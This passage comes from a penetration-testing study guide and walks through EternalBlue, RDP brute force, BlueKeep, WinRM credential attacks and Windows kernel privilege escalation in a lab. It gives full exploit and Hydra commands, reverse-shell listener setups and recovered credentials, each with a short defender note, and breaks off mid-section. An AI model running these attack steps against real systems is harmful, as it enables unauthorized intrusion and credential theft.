themselves. The standard workflow in the repository is:

```bash
git clone https://github.com/3ndG4me/AutoBlue-MS17-010
cd AutoBlue-MS17-010
python3 eternal_checker.py 10.10.10.12
cd shellcode
./shell_prep.sh
```

`shell_prep.sh` asks for the LHOST, LPORT, and payload type, then writes
`sc_x64.bin` and `sc_x64_kernel.bin`. You then start a listener and run:

```bash
python3 eternalblue_exploit7.py 10.10.10.12 \
shellcode/sc_x64_kernel.bin
```

The exact script names and arguments vary between repository versions, so
verify them against the README of the version you clone.

**Useful variations:**

```bash
python3 eternalblue_exploit7.py 10.10.10.12 \
shellcode/sc_x64_kernel.bin --groom 12
```

More grooming allocations can help on some builds and hurt on others.
Start with the default and change it only if the first attempt fails.

**Common mistakes and fixes:**

- Using the x86 shellcode on an x64 target. Fix: match the architecture
  from the SMB banner.
- Forgetting the listener before running the exploit. Fix: start
  `nc -lvnp 1234` or `multi/handler` first.
- Running the exploit twice without rebooting. Fix: the target can be left
  unstable. Reboot it in the lab.

**Worked example.** You clone AutoBlue, run the checker and get
`Target is vulnerable`, generate x64 shellcode with `LHOST=10.10.10.10`
and `LPORT=1234`, start a listener, run the exploit, and receive a SYSTEM
shell. You then run `whoami` and `systeminfo` to confirm the host.

**Lab question angle:** "Which tool can exploit MS17-010 without
Metasploit?" The answer is AutoBlue-MS17-010. "What is the target OS
build?" The answer comes from the SMB banner or the checker output.

**Why it works and how defenders stop it:** same SMBv1 bug, different
delivery. Defenders disable SMBv1 and patch.

**Memory aid:** AutoBlue is EternalBlue without the framework.

### 3.16 RDP: Discovery, Brute Force, and Login

**In one line:** RDP gives a graphical desktop on port 3389, it needs a
real account and clear-text password, and it can be moved to any port,
so you must scan for it rather than assume 3389.

**Theory in simple words.** The Remote Desktop Protocol is Microsoft's
proprietary GUI remote access protocol. You connect, authenticate with a
domain or local account, and get a full desktop. Unlike PsExec, which
sends commands, RDP gives you the screen, keyboard, and mouse.

For an attacker, RDP is a credential problem, not an exploit problem. If
you have a valid username and password, you are in. If you do not, you
brute-force. The protocol itself has had serious bugs (BlueKeep, block
3.17), but the everyday path is credentials.

Analogy: RDP is a remote-controlled door with a keypad. You can guess the
code, or you can find a flaw in the keypad itself.

**How it works:**

1. Scan for 3389, and also scan all ports, because administrators move RDP
   to hide it.
2. Confirm the service with an RDP scanner, which also reports the Windows
   version and whether NLA is required.
3. Brute-force with Hydra's `rdp` module.
4. Log in with `xfreerdp` or `rdesktop`.

**Hands-on.** Tool: Nmap for discovery, Metasploit `rdp_scanner` for
confirmation, Hydra for brute force, and `xfreerdp` for the session.

Purpose: full service scan of the RDP target.

```bash
nmap -sV 10.2.24.86
```

Sample output (abridged):

```text
Nmap scan report for 10.2.24.86
Host is up (0.0029s latency).
Not shown: 991 closed ports
PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds  Microsoft Windows Server 2008 R2 - 2012
3333/tcp  open  ssl/dec-notes?
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49163/tcp open  msrpc         Microsoft Windows RPC
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012
```

How to read it: there is no 3389. Port `3333` is open and Nmap guesses
`ssl/dec-notes?`, which is a wrong guess. The `?` means low confidence.
This is the classic "RDP moved to a random port" scenario. The high
`49152` to `49163` ports are dynamic RPC endpoints, normal on Windows.

Purpose: confirm that port 3333 really speaks RDP.

```bash
use auxiliary/scanner/rdp/rdp_scanner
set RHOSTS 10.2.24.86
set RPORT 3333
run
```

Part-by-part:

| Option | Meaning |
|--------|---------|
| `RHOSTS` | Target address |
| `RPORT` | Port to probe, here 3333 |
| `DETECT_NLA` | Report whether Network Level Authentication is required |
| `RDP_CLIENT_IP` | Client address reported during connect |
| `RDP_CLIENT_NAME` | Client computer name reported during connect |

Sample output:

```text
[*] 10.2.24.86:3333 - Detected RDP on 10.2.24.86:3333
    (Windows version: 6.3.9600) (Requires NLA: Yes)
[*] 10.2.24.86:3333 - Scanned 1 of 1 hosts (100% complete)
```

How to read it: `Detected RDP` confirms the port. `6.3.9600` is Windows
8.1 or Server 2012 R2. `Requires NLA: Yes` means the server wants
CredSSP before the login screen, which Hydra can still handle but which
rules out some older clients.

Purpose: brute-force the RDP login.

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/\
common_users.txt -P /usr/share/metasploit-framework/data/wordlists/\
unix_passwords.txt rdp://10.2.24.86 -s 3333
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `-L <file>` | Username list |
| `-P <file>` | Password list |
| `rdp://10.2.24.86` | Target and protocol |
| `-s 3333` | Non-standard port |
| `-t 1` | One connection at a time, recommended for RDP |
| `-W 3` | Wait three seconds between attempts |

Sample output:

```text
[WARNING] rdp servers often don't like many connections, use -t 1 or
-t 4 to reduce the number of parallel connections
[INFO] Reduced number of tasks to 4 (rdp does not like many parallel
connections)
[WARNING] the rdp module is experimental.
[DATA] max 4 tasks per 1 server, overall 4 tasks,
7063 login tries (1:7/p:1009), ~1766 tries per task
[DATA] attacking rdp://10.2.24.86:3333/
[3333][rdp] host: 10.2.24.86   login: sysadmin   password: samantha
[ERROR] freerdp: The connection failed to establish.
```

How to read it:

- The warnings are normal. Hydra's RDP module is marked experimental
  because RDP servers react badly to parallel logins.
- `1:7/p:1009` means 7 users and 1009 passwords.
- The hit line gives `login: sysadmin` and `password: samantha`.
- `[ERROR] freerdp: The connection failed to establish` appears after the
  hit. It is Hydra's client failing to keep the session open, not a
  failure of the credential.

Purpose: log in with the recovered credential.

```bash
xfreerdp /u:administrator /p:qwertyuiop /v:10.2.24.86:3333
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `/u:` | Username |
| `/p:` | Password |
| `/v:` | Target address and port |
| `/cert:ignore` | Skip certificate validation |
| `/dynamic-resolution` | Resize the session with the window |

Sample output (abridged):

```text
[ERROR][com.freerdp.crypto] - WARNING: CERTIFICATE NAME MISMATCH!
[ERROR][com.freerdp.crypto] - The hostname used for this connection
(10.2.24.86:3333) does not match the name given in the certificate:
[ERROR][com.freerdp.crypto] - Common Name (CN): WIN-OMCNBKR66MN
Certificate details for 10.2.24.86:3333 (RDP-Server):
      Common Name: WIN-OMCNBKR66MN
      Subject:     CN = WIN-OMCNBKR66MN
      Issuer:      CN = WIN-OMCNBKR66MN
```

How to read it: the certificate is self-signed and its common name is the
machine name, not the IP. That is normal for a workgroup Windows host. The
warning does not block the login; the desktop opens after you accept it.
`WIN-OMCNBKR66MN` is also a useful finding, because it is the computer
name.

**Useful variations:**

```bash
xfreerdp /u:administrator /p:qwertyuiop /v:10.2.24.86:3333 \
/cert:ignore /dynamic-resolution
rdesktop -u administrator -p qwertyuiop 10.2.24.86:3333
```

`/cert:ignore` suppresses the certificate prompt. `rdesktop` is an older
alternative client that some labs still use.

**Common mistakes and fixes:**

- Scanning only 3389 and concluding RDP is absent. Fix: scan all ports.
- Using the default 16 Hydra threads. Fix: use `-t 1` or `-t 4`, because
  RDP drops connections under load.
- Reading the `freerdp` error as a failed login. Fix: check whether the
  hit line already printed the credential.

**Worked example.** You scan `10.2.24.86`, see no 3389 but see 3333, run
`rdp_scanner` on 3333, confirm RDP with Windows 6.3.9600 and NLA
required, brute-force with Hydra, get `sysadmin:samantha`, and log in with
`xfreerdp`. You now have a desktop, which is the best position for reading
files and running GUI tools.

**Lab question angle:** "What port is RDP running on?" or "What is the
computer name of the RDP host?" The port comes from the scan, and the
computer name comes from the RDP certificate.

**Why it works and how defenders stop it:** RDP accepts password
authentication and often has no lockout in lab images. Defenders require
NLA, enforce account lockout, put RDP behind a VPN or jump host, and use
certificate-based authentication.

**Memory aid:** No 3389 does not mean no RDP. Scan all ports.

### 3.17 BlueKeep: CVE-2019-0708

**In one line:** BlueKeep is a pre-authentication use-after-free bug in
Windows RDP that lets an unauthenticated attacker run code in kernel mode,
and it is the RDP equivalent of EternalBlue.

**Theory in simple words.** The RDP service handles a virtual channel
called `MS_T120`. If a client binds that channel to the wrong slot, the
service frees memory it still references, and the attacker can reuse that
freed memory to run code. Because the bug is in the kernel RDP driver, the
code runs at SYSTEM level, and because it happens before authentication,
you do not need a single credential.

Analogy: a hotel clerk hands you a room key, takes the key back, but
forgets to update the register. You keep a copy, walk back in, and the
register still says the room is yours.

**The facts from the notes:**

- Made public by Microsoft in May 2019.
- Patch released May 14, 2019.
- About 1 million systems worldwide were vulnerable at disclosure.
- Affects Windows XP, Vista, Windows 7, and Windows Server 2008 and 2008
  R2. It does not affect Windows 8 and later, because the vulnerable code
  was rewritten.

**How it works:**

1. The attacker connects to 3389 and negotiates RDP.
2. It requests the `MS_T120` channel and binds it in a way the service
   does not expect.
3. The service frees the channel object but keeps a reference to it.
4. The attacker reallocates that memory with controlled data.
5. The controlled data becomes a function pointer, and the attacker's
   shellcode runs in kernel mode.
6. The payload runs as SYSTEM.

**The risk the notes warn about.** Targeting kernel memory can crash the
host. BlueKeep exploits are less stable than EternalBlue, and a failed
attempt often produces a blue screen. In a real engagement you would
schedule this carefully. In the exam lab, a crash means you lose the
target, so check first and exploit once.

**How you check for it:**

- Metasploit: `auxiliary/scanner/rdp/cve_2019_0708_bluekeep`
- Metasploit exploit: `exploit/windows/rdp/cve_2019_0708_bluekeep_rce`
- Nmap: `--script rdp-vuln-ms12-020` is a different bug; for BlueKeep the
  reliable check is the Metasploit auxiliary module.

**Hands-on.** Tool: Metasploit BlueKeep modules.

Purpose: find the modules.

```bash
search BlueKeep
```

Sample output:

```text
 #  Name                                        Date        Rank
 -  ----                                        ----        ----
 0  auxiliary/scanner/rdp/cve_2019_0708_bluekeep 2019-05-14  normal
 1  exploit/windows/rdp/cve_2019_0708_bluekeep_rce 2019-05-14 manual
```

How to read it: entry 0 is the checker. Entry 1 is the exploit, and its
rank is `manual`, which means Metasploit does not consider it reliable
enough to run without thought. That matches the crash warning.

Purpose: run the exploit with automatic targeting.

```bash
use exploit/windows/rdp/cve_2019_0708_bluekeep_rce
set RHOSTS 10.10.10.7
set LHOST 10.10.10.10
exploit
```

Sample output (first attempt, aborted):

```text
[*] Started reverse TCP handler on 10.10.10.10:4444
[*] 10.10.10.7:3389 - Running automatic check
[*] 10.10.10.7:3389 - Using auxiliary/scanner/rdp/cve_2019_0708_bluekeep
[+] 10.10.10.7:3389 - The target is vulnerable. The target attempted
    cleanup of the incorrectly-bound MS_T120 channel.
[*] 10.10.10.7:3389 - Exploit aborted due to failure: bad-config:
    Set the most appropriate target manually.
    If you are targeting 2008, make sure fDisableCam=0 !
[*] Exploit completed, but no session was created.
```

How to read it: the check passed. The exploit then refused to continue
because automatic targeting could not identify the virtualisation platform
well enough to pick the right kernel offsets. This is not a failure of the
vulnerability. It is the module asking you to choose the target yourself.

Purpose: list the targets and pick the right one.

```bash
show targets
```

Sample output:

```text
 Id  Name
 --  ----
 0   Automatic targeting via fingerprinting
 1   Windows 7 SP1 / 2008 R2 (6.1.7601 x64)
 2   Windows 7 SP1 / 2008 R2 (6.1.7601 x64 - Virtualbox 6)
 3   Windows 7 SP1 / 2008 R2 (6.1.7601 x64 - VMWare 14)
 4   Windows 7 SP1 / 2008 R2 (6.1.7601 x64 - VMWare 15)
 5   Windows 7 SP1 / 2008 R2 (6.1.7601 x64 - VMWare 15.1)
 6   Windows 7 SP1 / 2008 R2 (6.1.7601 x64 - Hyper-V)
 7   Windows 7 SP1 / 2008 R2 (6.1.7601 x64 - AWS)
 8   Windows 7 SP1 / 2008 R2 (6.1.7601 x64 - QEMU/KVM)
```

How to read it: every target is the same Windows build, `6.1.7601 x64`,
and the difference is the hypervisor. The kernel offsets depend on how the
virtual machine lays out memory, so the module needs to know whether the
target runs on VirtualBox, VMware, Hyper-V, AWS, or QEMU. The notes pick
target 2, VirtualBox 6, because the lab VM runs on VirtualBox.

Purpose: run the exploit with the correct target.

```bash
set target 2
exploit
```

Sample output (abridged):

```text
[*] 10.10.10.7:3389 - Using CHUNK grooming strategy.
    Size 250MB, target address 0xfffffa8011e07000, Channel count 1.
[+] 10.10.10.7:3389 - | Entering Danger Zone |
[*] 10.10.10.7:3389 - Surfing channels ...
[*] 10.10.10.7:3389 - Lobbing eggs ...
```

The screenshot ends here. The session line is below the frame.

How to read it: `Entering Danger Zone` is the module's own warning that
the next packets can crash the host. `Surfing channels` and
`Lobbing eggs` are the grooming steps. If the host survives, a SYSTEM
session opens.

**Useful variations:**

```bash
set target 1
set AutoCheck false
```

Target 1 is the generic 2008 R2 x64 build, which works on bare metal and
on hypervisors the module does not recognise. `AutoCheck false` skips the
checker when you already know the host is vulnerable and want to save
time.

**Common mistakes and fixes:**

- Leaving `target 0` and getting `bad-config`. Fix: `show targets` and
  pick the hypervisor.
- Running the exploit repeatedly after a failure. Fix: each attempt risks
  a crash. Check the host is still up before retrying.
- Confusing BlueKeep with MS12-020. Fix: MS12-020 is an older RDP DoS bug
  with a different module.

**Worked example.** You scan `10.10.10.7`, see 3389 open, run the BlueKeep
checker, get `The target is vulnerable`, run the exploit with automatic
targeting, get `bad-config`, run `show targets`, pick target 2 because the
lab uses VirtualBox, and re-run. The grooming lines appear and a SYSTEM
session opens.

**Lab question angle:** "Which CVE is BlueKeep?" The answer is
CVE-2019-0708. "Why does the exploit need a manual target?" Because the
kernel offsets depend on the hypervisor.

**Why it works and how defenders stop it:** the RDP kernel driver frees
memory it still uses, before authentication. Defenders patch, enable NLA,
and block 3389 from untrusted networks.

**Memory aid:** BlueKeep is EternalBlue for RDP, and it can blue-screen
the host.

### 3.18 WinRM: crackmapexec, evil-winrm, and winrm_login

**In one line:** WinRM is Windows remote management over HTTP on 5985 or
HTTPS on 5986, and valid credentials give you a PowerShell shell with no
exploit at all.

**Theory in simple words.** Windows Remote Management is Microsoft's
implementation of the WS-Management protocol. Administrators use it to
run commands, configure systems, and manage hosts remotely. It listens on
5985 for HTTP and 5986 for HTTPS. It enforces access control through
authentication, so the entire attack is a credential attack.

Analogy: WinRM is a service window at the back of the building where
staff can hand in work orders. If you have a staff badge, you can hand in
any order you like.

**How it works:**

1. Find 5985 or 5986 open.
2. Brute-force with `crackmapexec winrm` or Metasploit's `winrm_login`.
3. Confirm the credential. crackmapexec prints `(Pwn3d!)` when the account
   has administrative rights over WinRM.
4. Run commands with `-x`, or open an interactive shell with
   `evil-winrm`.

**Hands-on.** Tool: crackmapexec, a Swiss-army knife for SMB, WinRM, LDAP,
and MSSQL. It ships on Kali.

Purpose: confirm WinRM is the service on 5985.

```bash
nmap -sV -p 5985 10.2.18.45
```

Sample output:

```text
PORT     STATE SERVICE VERSION
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

How to read it: `Microsoft HTTPAPI httpd 2.0` is the generic HTTP stack
that WinRM uses. Nmap cannot tell WinRM from any other HTTPAPI service by
banner alone, so the port number is the real clue.

Purpose: brute-force the WinRM login.

```bash
crackmapexec winrm 10.2.18.45 -u administrator \
-p /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `winrm` | Protocol module to use |
| `10.2.18.45` | Target address |
| `-u administrator` | Single username to try |
| `-p <file>` | Password list, or a single password |
| `-x "<cmd>"` | Command to run after a successful login |
| `-H <hash>` | Authenticate with an NT hash instead of a password |

Sample output (successful run with the found password):

```text
10.2.18.45  5985  NONE  http://10.2.18.45:5985/wsman
10.2.18.45  5985  NONE  [+] None\administrator:tinkerbell (Pwn3d!)
10.2.18.45  5985  NONE  [+] Executed command
10.2.18.45  5985  NONE  server\administrator
```

How to read it:

- The first line is the WinRM endpoint URL.
- `None\administrator:tinkerbell` is the credential. `None` is the domain,
  which means a local account.
- `(Pwn3d!)` means the account has administrative rights, so you can run
  commands and not just authenticate.
- `server\administrator` is the output of `whoami`, which confirms the
  identity on the target.

Purpose: run a command and collect host information.

```bash
crackmapexec winrm 10.2.18.45 -u administrator -p tinkerbell \
-x "systeminfo"
```

Sample output (abridged):

```text
10.2.18.45  5985  NONE  [+] None\administrator:tinkerbell (Pwn3d!)
10.2.18.45  5985  NONE  [+] Executed command
10.2.18.45  5985  NONE
Host Name:                                 SERVER
OS Name:                                   Microsoft Windows Server 2019
OS Version:                                10.0.17763 N/A Build 17763
OS Manufacturer:                           Microsoft Corporation
OS Configuration:                          Standalone Server
Registered Owner:                          EC2
System Manufacturer:                       Xen
System Model:                              HVM domU
```

How to read it: `Server 2019` with build `17763` confirms the version.
`Registered Owner: EC2` and `System Manufacturer: Xen` tell you the host
runs on AWS. That matters for choosing exploit targets later, exactly as
it did for BlueKeep.

Purpose: open an interactive PowerShell shell.

```bash
evil-winrm.rb -u administrator -p 'tinkerbell' -i 10.2.18.45
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `-u` | Username |
| `-p` | Password |
| `-i` | Target IP |
| `-H` | NT hash instead of a password |
| `-S` | Use HTTPS on 5986 |

Sample session:

```text
PS C:\Users\Administrator\Documents> whoami
server\administrator

PS C:\Users\Administrator\Documents> ipconfig

Windows IP Configuration

Ethernet adapter Ethernet:

   IPv4 Address. . . . . . . . . . . : 10.2.18.45
   Subnet Mask . . . . . . . . . . . : 255.255.240.0
   Default Gateway . . . . . . . . . : 10.2.16.1
```

How to read it: you are in a PowerShell prompt on the target. `ipconfig`
gives you the network position, which is what you need to decide whether
this host can reach a second subnet.

**The Metasploit alternative.** The notes also show the `winrm_login`
module, which is useful when you want results in the Metasploit database.

Purpose: brute-force WinRM with Metasploit.

```bash
msfconsole -q
use auxiliary/scanner/winrm/winrm_login
set RHOSTS demo.ine.local
set USER_FILE /usr/share/metasploit-framework/data/wordlists/\
common_users.txt
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/\
unix_passwords.txt
set VERBOSE false
set PASSWORD anything
exploit
```

Part-by-part:

| Option | Meaning |
|--------|---------|
| `RHOSTS` | Target host or name |
| `USER_FILE` | Username list |
| `PASS_FILE` | Password list |
| `VERBOSE` | `false` hides failed attempts |
| `PASSWORD` | Required placeholder in recent versions |

> **TRAP:** In recent Metasploit versions, `winrm_login` refuses to run
> unless `PASSWORD` is set, even when you are using `PASS_FILE`. Set it to
> any value, as the notes do with `anything`. The module still uses the
> file. The notes say the run takes about two to three minutes.

**Useful variations:**

```bash
crackmapexec winrm 10.2.18.45 -u users.txt -p pass.txt --continue-on-success
crackmapexec winrm 10.2.18.45 -u administrator -H <ntlm> -x whoami
```

`--continue-on-success` keeps testing after the first hit, which finds
every valid account instead of stopping at one. `-H` is pass-the-hash over
WinRM, covered in block 3.30.

**Common mistakes and fixes:**

- Using `-p` with a file path but no `-u` list. Fix: `-u` accepts a file
  too, so both sides can be lists.
- Missing `(Pwn3d!)` and assuming failure. Fix: without `(Pwn3d!)` the
  credential is valid but not administrative, so you can authenticate and
  maybe read, but not execute.
- Forgetting `set PASSWORD` in Metasploit. Fix: set it to any value.

**Worked example.** You scan `10.2.18.45`, see 5985, run crackmapexec with
the `administrator` account and the Unix password list, get
`administrator:tinkerbell (Pwn3d!)`, run `systeminfo` to confirm Server
2019 build 17763, then open `evil-winrm` and run `ipconfig` to record the
network.

**Lab question angle:** "Which port does WinRM use for HTTP?" The answer
is 5985. "What does `(Pwn3d!)` mean?" It means the credential has
administrative access over WinRM.

**Why it works and how defenders stop it:** WinRM is designed to accept
remote administrative commands, so a valid admin credential is full
control. Defenders restrict WinRM to management networks, require HTTPS,
enable account lockout, and remove unnecessary local admin rights.

**Memory aid:** 5985 plus a valid admin equals a PowerShell shell.

### 3.19 Windows Privilege Escalation and the Kernel

**In one line:** Privilege escalation is turning a normal account into
Administrator or SYSTEM, and on Windows the two main routes are kernel
exploits and misconfigured privileges.

**Theory in simple words.** The notes define privilege escalation as
"exploiting vulnerabilities or misconfigurations in systems to elevate
privileges from one user to another, typically to a user with
administrative or root access." It is the step that decides whether a
penetration test succeeds, because most useful post-exploitation actions
need administrative rights.

Analogy: you got into the building with a visitor badge. Privilege
escalation is finding the drawer with the staff badges.

**The Windows kernel.** The kernel is the core program of the operating
system. It has complete control over every resource and every piece of
hardware, and it acts as the translation layer between hardware and
software. Windows NT is the kernel in every modern Windows version, and it
runs code in two modes:

| Mode | Access | What runs there |
|------|--------|-----------------|
| User mode | Limited, mediated by the kernel | Normal applications, services |
| Kernel mode | Unrestricted hardware access | Kernel, drivers, core OS |

A bug in user-mode code crashes an application. A bug in kernel-mode code
crashes the whole machine, and if an attacker can control the bug, the
attacker's code runs with the kernel's unrestricted access. That is why
kernel exploits give SYSTEM.

**How kernel exploitation works (from the notes):**

1. Identify kernel vulnerabilities on the target. This means matching the
   exact build and patch level against known CVEs.
2. Download, compile, and transfer the exploit to the target.
3. Run it. If it works, you get a SYSTEM shell.
4. If it fails, the host may crash. Kernel exploits are not forgiving.

**The two families of Windows privilege escalation:**

- **Kernel exploits:** a missing patch in the kernel or a driver. High
  impact, high risk of crashing, and version-specific.
- **Misconfiguration abuse:** UAC bypass, token impersonation, unquoted
  service paths, weak service permissions, writable scheduled tasks. Lower
  risk, and often more reliable.

**Worked example.** You land as `Win7-PC\Accountant` through a web
application exploit. `getsystem` fails. You run
`local_exploit_suggester`, which lists seven candidate kernel exploits.
You pick one that matches the build, run it, and get a SYSTEM session.

**Lab question angle:** "What is the difference between user mode and
kernel mode?" The answer is the level of access: user mode is restricted
and mediated, kernel mode is unrestricted. "Why do kernel exploits give
SYSTEM?" Because the exploit code runs with kernel privileges.

**Why it works and how defenders stop it:** kernels and drivers are
written in C and run with full privilege, so a memory bug there is
catastrophic. Defenders patch, enable driver signature enforcement, use
exploit protection features, and apply the principle of least privilege.

**Memory aid:** User mode asks permission. Kernel mode is permission.

### 3.20 Finding Kernel Exploits: Two Suggesters

**In one line:** Windows-Exploit-Suggester compares a `systeminfo` dump
against a vulnerability database, and Metasploit's
`local_exploit_suggester` tests a live session against its exploit
modules. Both answer "which missing patch can I use."

**Theory in simple words.** You cannot memorise which build is vulnerable
to which CVE. You do not have to. You collect the patch level, feed it to
a tool, and the tool returns a list of candidate exploits with references.
Then you pick one that matches the architecture and try it.

Analogy: a doctor does not memorise every drug interaction. They run your
test results through a database and read the warnings.

**How it works:**

1. Get a session on the target.
2. Collect `systeminfo` output, or use the live session directly.
3. Run one of the two suggesters.
4. Read the candidate list. Prefer exploits marked with a Metasploit
   module, because they are easier to run.
5. Match the architecture (x86 or x64) and the exact build.
6. Run the exploit and confirm the new identity.

**Hands-on.** Tool: Metasploit `post/multi/recon/local_exploit_suggester`.

Purpose: confirm the session and its privileges.

```bash
sessions
sessions 3
getuid
getprivs
```

Sample output:

```text
 Id  Name         Type         Information              Connection
 --  ----         ----         -----------              ----------
 2   powershell   windows      Accountant @ WIN7-PC     10.10.10.10:4444
 3   meterpreter  x64/windows  Win7-PC\Accountant      10.10.10.10:4433

meterpreter > getuid
Server username: Win7-PC\Accountant
meterpreter > getprivs

Enabled Process Privileges
==========================
SeChangeNotifyPrivilege
SeIncreaseWorkingSetPrivilege
SeShutdownPrivilege
SeTimeZonePrivilege
SeUndockPrivilege
```

How to read it: `Accountant` is a normal user. The privilege list has only
five entries, and none of them are `SeDebugPrivilege`,
`SeImpersonatePrivilege`, or `SeTakeOwnershipPrivilege`. That tells you
token impersonation is not available, so a kernel exploit is the likely
path.

Purpose: try the built-in escalation first.

```bash
getsystem
```

Sample output:

```text
[-] priv_elevate_getsystem: Operation failed: This function is not
    supported on this system. The following was attempted:
[-] Named Pipe Impersonation (In Memory/Admin)
[-] Named Pipe Impersonation (Dropper/Admin)
[-] Token Duplication (In Memory/Admin)
[-] Named Pipe Impersonation (RPCSS variant)
```

How to read it: `getsystem` tried four techniques and all failed. The
message `This function is not supported on this system` means the host
does not expose the primitives the techniques need. This is common on
patched Windows 7. Do not keep retrying; move to a kernel exploit.

Purpose: run the suggester against the session.

```bash
background
search suggester
use post/multi/recon/local_exploit_suggester
set SESSION 3
run
```

Sample output:

```text
[*] Collecting local exploits for x64/windows...
[*] 31 exploit checks are being tried...
[+] exploit/windows/local/bypassuac_dotnet_profiler: vulnerable
[+] exploit/windows/local/bypassuac_sdclt: vulnerable
[+] exploit/windows/local/cve_2019_1458_wizardopium: vulnerable
[+] exploit/windows/local/cve_2020_1054_drawiconex_lpe: vulnerable
[+] exploit/windows/local/ms10_092_schelevator: vulnerable
[+] exploit/windows/local/ms16_014_wmi_recv_notif: vulnerable
[+] exploit/windows/local/tokenmagic: vulnerable
[*] exploit/windows/local/virtual_box_opengl_escape: service is
    running, but could not be validated
[*] Post module execution completed
```

How to read it:

- `31 exploit checks` is the number of modules it tested.
- Each `[+]` line is a module that reported the target as vulnerable.
- `bypassuac_*` modules need your user to be in the local administrators
  group. `Accountant` is not, so those are not usable here.
- `ms16_014_wmi_recv_notif` is a kernel exploit that works from a normal
  user, which matches this situation.
- `virtual_box_opengl_escape` is a `[*]` line, not a `[+]`. The service is
  present but the module could not confirm the bug, so treat it as a
  maybe.

Purpose: run the chosen kernel exploit.

```bash
use exploit/windows/local/ms16_014_wmi_recv_notif
set SESSION 3
set LPORT 4422
exploit
```

Sample output:

```text
[*] Started reverse TCP handler on 10.10.10.10:4422
[*] Reflectively injecting the exploit DLL and running it...
[*] Launching netsh to host the DLL...
[+] Process 3240 launched.
[*] Reflectively injecting the DLL into 3240...
[+] Exploit finished, wait for (hopefully privileged) payload
    execution to complete.
[*] Sending stage (200262 bytes) to 10.10.10.7
[*] Meterpreter session 4 opened
    (10.10.10.10:4422 -> 10.10.10.7:49183) at 2021-12-26 19:44:02
```

How to read it: `netsh` is the process the exploit abuses. `Process 3240
launched` and `Reflectively injecting the DLL` are the injection steps.
`session 4 opened` is the new session, which should be SYSTEM. Always
confirm with `getuid`; a new session does not automatically mean a
privileged one.

**The offline alternative.** Windows-Exploit-Suggester works from a
`systeminfo` text file, so you can run it without a session. It is at
`https://github.com/AonCyberLabs/Windows-Exploit-Suggester`.

Purpose: compare a `systeminfo` dump against the Microsoft bulletin
database.

```bash
./windows-exploit-suggester.py --database 2021-12-26-mssb.xls \
--systeminfo ~/Desktop/win7.txt
```

Part-by-part:

| Part | Meaning |
|------|---------|
| `--database <file>` | Local copy of the Microsoft security bulletin data |
| `--systeminfo <file>` | File with the target's `systeminfo` output |
| `--update` | Download a fresh database |

Sample output (abridged):

```text
[*] initiating winsploit version 3.3...
[*] database file detected as xls or xlsx based on extension
[*] attempting to read from the systeminfo input file
[+] systeminfo input file read successfully (ascii)
[*] comparing the 2 hotfix(es) against the 386 potential bulletins(s)
    with a database of 137 known exploits
[*] there are now 386 remaining vulns
[+] windows version identified as 'Windows 7 SP1 64-bit'

[E] MS16-135: Security Update for Windows Kernel-Mode Drivers
    https://www.exploit-db.com/exploits/41015/ -- Microsoft Windows
    Kernel - 'win32k.sys' 'NtSetWindowLongPtr' Privilege Escalation
[E] MS16-098: Security Update for Windows Kernel-Mode Drivers
    https://www.exploit-db.com/exploits/41020/ -- Microsoft Windows
    8.1 (x64) - RGNOBJ Integer Overflow (MS16-098)
```

How to read it:

- `2 hotfix(es)` means the target has almost no patches installed. That is
  why 386 bulletins remain.
- `[E]` means an Exploit-DB proof of concept exists. `[M]` would mean a
  Metasploit module exists.
- `Windows 7 SP1 64-bit` is the identified build, which you must match
  against the exploit.
- MS16-135 is the one the notes use, with Exploit-DB 41015.

**Useful variations:**

```bash
./windows-exploit-suggester.py --update
./windows-exploit-suggester.py --database mssb.xls \
--systeminfo win7.txt --quiet
```

`--update` refreshes the database. `--quiet` prints only the exploit
lines, which is easier to read on a host with hundreds of missing patches.

**Common mistakes and fixes:**

- Running the suggester against the wrong session. Fix: check `SESSION`
  with `show options` before `run`.
- Picking a `bypassuac_*` module when your user is not a local
  administrator. Fix: check `net localgroup administrators` first.
- Trusting `[+]` blindly. Fix: the suggester tests for the presence of a
  vulnerable component, not for exploitability. Confirm with `getuid`
  after the run.

**Worked example.** You have session 3 as `Accountant`. `getsystem` fails.
You background the session, run `local_exploit_suggester`, and get seven
candidates. You rule out the UAC bypasses because the user is not an
administrator, pick `ms16_014_wmi_recv_notif`, set `LPORT 4422` to avoid a
port clash, run it, and get session 4. `getuid` shows
`NT AUTHORITY\SYSTEM`.

**Lab question angle:** "Which privilege escalation exploit works on this
host?" The answer is the module that returns `[+]` and matches your
privilege level. "How many patches are missing?" The answer is the
`remaining vulns` count from Windows-Exploit-Suggester.

**Why it works and how defenders stop it:** unpatched kernels keep known
bugs, and the suggesters simply compare versions. Defenders patch, use
application allow-listing, and monitor for known exploit binaries.

**Memory aid:** `getsystem` first, suggester second, kernel exploit third.

### 3.21 Running a Kernel Exploit by Hand: MS16-135

**In one line:** When a suggester names an Exploit-DB entry instead of a
Metasploit module, you upload the compiled exploit, run it with the right
OS argument, and get SYSTEM.

**Theory in simple words.** MS16-135 is a privilege escalation bug in
`win32k.sys`, the Windows kernel driver that handles graphics. The bug
lets a normal user corrupt a kernel object and run code in kernel mode.
The public exploit is Exploit-DB 41015, a compiled `.exe` that asks you
which Windows version you are targeting.

Analogy: the suggester hands you a key with a label. You still have to
walk to the right door and turn it.

**How it works:**

1. The suggester names MS16-135 and Exploit-DB 41015.
2. You download the compiled binary, or compile the `.c` source yourself.
3. You upload it to a writable folder on the target, usually `C:\Temp`.
4. You open a shell and run it with the OS argument.
5. The exploit spawns a new `cmd.exe` running as SYSTEM.
6. You confirm with `whoami`.

**Hands-on.** Tool: Exploit-DB 41015, the compiled MS16-135 exploit. The
source and the compiled mirror are:

```text
